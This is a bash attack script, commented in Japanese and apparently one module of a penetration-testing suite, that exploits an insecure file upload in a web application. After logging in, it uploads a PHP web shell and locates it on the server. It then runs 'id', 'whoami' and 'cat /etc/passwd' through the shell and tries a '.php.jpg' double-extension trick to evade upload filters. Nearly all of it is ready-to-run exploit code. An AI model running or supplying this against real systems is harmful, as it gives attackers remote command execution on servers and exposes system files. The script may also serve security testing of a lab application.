#!/bin/bash
# 安全でないファイルアップロード
# PHP ウェブシェルをアップロードしてリモートコード実行

source "$(dirname "$0")/common.sh"

CREDS="${ATTACKER_CREDS:-user1@example.com:password}"
EMAIL=$(echo "$CREDS" | cut -d: -f1)
PASS=$(echo "$CREDS" | cut -d: -f2-)

log "=== 安全でないファイルアップロード ==="
log "ログイン: $EMAIL"
login "$EMAIL" "$PASS" > /dev/null
sleep_delay

# ウェブシェルペイロード
WEBSHELL='<?php system($_GET["cmd"]); ?>'
WEBSHELL_ADVANCED='<?php if(isset($_REQUEST["cmd"])){ $cmd=$_REQUEST["cmd"]; system($cmd); } ?>'

# Step1: 無害なファイルで動作確認
log "Step1: テキストファイルをアップロード..."
CSRF=$(get_csrf "/files")
echo "test content" > /tmp/test.txt
STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
    -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
    -X POST "$BASE_URL/files/upload" \
    -F "_token=$CSRF" \
    -F "file=@/tmp/test.txt;type=text/plain")
ok "テキストアップロード: HTTP $STATUS"
sleep_delay

# Step2: PHP ウェブシェルをアップロード
log "Step2: PHP ウェブシェルをアップロード..."
echo "$WEBSHELL" > /tmp/shell.php
CSRF=$(get_csrf "/files")
RESP=$(curl -s \
    -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
    -X POST "$BASE_URL/files/upload" \
    -F "_token=$CSRF" \
    -F "file=@/tmp/shell.php;type=application/x-php")

HTTP_CODE=$(curl -s -o /dev/null -w "%{http_code}" \
    -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
    -X POST "$BASE_URL/files/upload" \
    -F "_token=$CSRF" \
    -F "file=@/tmp/shell.php;type=application/x-php" \
    -L)
ok "ウェブシェルアップロード: HTTP $HTTP_CODE"
sleep_delay

# Step3: アップロードされたウェブシェルのパスを探す
log "Step3: アップロードされたファイルのパスを探索..."
FILES_PAGE=$(get "/files")
SHELL_PATH=$(echo "$FILES_PAGE" | grep -oP 'files/[a-f0-9-]+\.php' | head -1)
if [ -n "$SHELL_PATH" ]; then
    ok "ウェブシェルパス発見: /storage/$SHELL_PATH"

    # Step4: ウェブシェルを経由してコマンド実行
    log "Step4: ウェブシェル経由でコマンド実行..."
    SHELL_URL="$BASE_URL/storage/$SHELL_PATH"
    CMD_RESP=$(curl -s "$SHELL_URL?cmd=id")
    if echo "$CMD_RESP" | grep -qi "uid="; then
        ok "!!! RCE 成功: $CMD_RESP !!!"
        log "コマンド: whoami"
        curl -s "$SHELL_URL?cmd=whoami"
        log "コマンド: cat /etc/passwd"
        curl -s "$SHELL_URL?cmd=cat+/etc/passwd" | head -5
    else
        warn "ウェブシェルが実行されなかった: $CMD_RESP"
    fi
else
    warn "ウェブシェルのパスが見つからない"
fi

# Step5: 二重拡張子でフィルター回避を試みる
log "Step5: 二重拡張子 .php.jpg でアップロード..."
cp /tmp/shell.php /tmp/shell.php.jpg
CSRF=$(get_csrf "/files")
curl -s -o /dev/null \
    -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
    -X POST "$BASE_URL/files/upload" \
    -F "_token=$CSRF" \
    -F "file=@/tmp/shell.php.jpg;type=image/jpeg"
ok "二重拡張子アップロード完了"

rm -f /tmp/test.txt /tmp/shell.php /tmp/shell.php.jpg
log "ファイルアップロード攻撃完了"
